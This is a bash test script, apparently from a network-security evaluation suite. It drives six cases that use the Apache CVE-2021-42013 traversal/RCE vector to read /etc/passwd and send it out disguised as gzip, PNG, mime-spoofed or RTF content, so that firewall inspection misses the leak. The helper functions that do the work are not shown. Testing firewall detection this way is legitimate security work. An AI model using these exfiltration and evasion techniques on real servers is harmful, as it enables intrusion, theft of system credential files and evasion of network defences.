#!/bin/bash
# OUTPUT SMUGGLING suite (strict, TP): the CVE-2021-42013 traversal request
# vector is used to fetch the SERVER-SIDE output smuggler (wrap.cgi) over raw
# TCP. The victim Apache wraps the exfiltrated /etc/passwd inside a legitimate
# file type — gzip, PNG (image/* with text chunk), or an image/png mime
# mismatch — so the egress bytes an NGFW inspects are a plausible file, never a
# plaintext password file. The request itself travels the same traversal path as
# the RCE. Every case must leak root:x: (decoded where compressed).
set -u
DIR=test_out
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

evasion "1. Legit-file output: gzip"
wrap_get o1_out_gzip gzip "" "HTTP/1.1" yes

evasion "2. Legit-file output: PNG (image/*) with text chunk"
wrap_get o2_out_png_tex png "" "HTTP/1.1" yes

evasion "3. Legit-file output: image/png mime mismatch"
wrap_get o3_out_mime_spoof mime "" "HTTP/1.1" yes

evasion "4. Legit-file output: RTF-as-doc (chunked response)"
wrap_get o4_out_doc_rtf rtf "" "HTTP/1.1" yes

evasion "5. Output smuggled over HTTP/1.0 (no chunking)"
wrap_get o5_out_gzip_http10 gzip "" "HTTP/1.0" yes

evasion "6. Output smuggled with HTTP/1.1 chunked transfer"
wrap_get o6_out_png_chunked png "" "HTTP/1.1" yes

finish